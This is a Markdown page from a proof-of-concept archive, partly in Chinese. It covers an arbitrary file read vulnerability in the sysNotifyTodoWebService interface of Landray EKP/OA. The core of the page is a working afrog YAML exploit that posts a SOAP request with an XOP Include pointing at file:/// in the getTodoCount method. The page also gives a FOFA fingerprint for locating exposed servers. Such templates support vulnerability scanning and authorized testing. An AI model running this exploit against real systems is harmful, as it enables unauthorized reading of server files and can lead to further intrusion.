---
title: 'landray-oa-sysNotifyTodoWebService-fileread: Landray OA sysNotifyTodoWebService File Read'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-sysNotifyTodoWebService-fileread.yaml
biupoc_url: https://poc.biu.life/ti/2I-eBFpeSsgzmPI1JwZGu4eeWiefavqjqgZBnVKgimGOP48rHny_9WpFUgon5mG5E62-qZI_llJPYUBIwgvX2nBf3vl1zmjt407qqZO5JM8yWLIkxC4
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://developer.volcengine.com/articles/7381543614968496138
- https://mrxn.net/jswz/landray-ekp-sys-webservice-sqli.html
- https://www.cnblogs.com/lovesaber157/p/18531651
- https://forum.90sec.com/t/topic/1456
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://www.zhousa.com/archives/70576.html
---

# landray-oa-sysNotifyTodoWebService-fileread: Landray OA sysNotifyTodoWebService File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2I-eBFpeSsgzmPI1JwZGu4eeWiefavqjqgZBnVKgimGOP48rHny_9WpFUgon5mG5E62-qZI_llJPYUBIwgvX2nBf3vl1zmjt407qqZO5JM8yWLIkxC4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray OA System sysNotifyTodoWebService interface has an arbitrary file read vulnerability.The vulnerability exists in the getTodoCount method which can be exploited to read arbitrary files on the system.FOFA: body="Com_Parameter"

## PoC

```yaml
id: landray-oa-sysNotifyTodoWebService-fileread
info:
  name: Landray OA sysNotifyTodoWebService File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Landray OA System sysNotifyTodoWebService interface has an arbitrary file read vulnerability.
    The vulnerability exists in the getTodoCount method which can be exploited to read arbitrary files on the system.
    FOFA: body="Com_Parameter"
  reference:
    - https://github.com/wy876/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
  tags: landray,lfi,fileread
  created: 2024/12/30

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /sys/webservice/sysNotifyTodoWebService
      headers:
        Content-Type: multipart/related; boundary=----WebKitFormBoundary{{rboundary}}
        SOAPAction: ""
        Accept-Encoding: gzip, deflate
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="a"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.notify.sys.kmss.landray.com/">
        <soapenv:Header/>
        <soapenv:Body>
            <web:getTodoCount>
                <arg0>
                    <beginTimeStamp>a</beginTimeStamp>
                    <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///"/></count>
                </arg0>
            </web:getTodoCount>
        </soapenv:Body>
        </soapenv:Envelope>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 500 &&  response.body.bcontains(b'Unmarshalling Error')
expression: r0()
```

独立文件：[`pocs/2025/2025_landray-oa-sysnotifytodowebservice-fileread-landray-oa-sysnotifytodowebservice-file-read.yaml`](../../pocs/2025/2025_landray-oa-sysnotifytodowebservice-fileread-landray-oa-sysnotifytodowebservice-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-sysNotifyTodoWebService-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://developer.volcengine.com/articles/7381543614968496138
- https://mrxn.net/jswz/landray-ekp-sys-webservice-sqli.html
- https://www.cnblogs.com/lovesaber157/p/18531651
- https://forum.90sec.com/t/topic/1456
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://www.zhousa.com/archives/70576.html
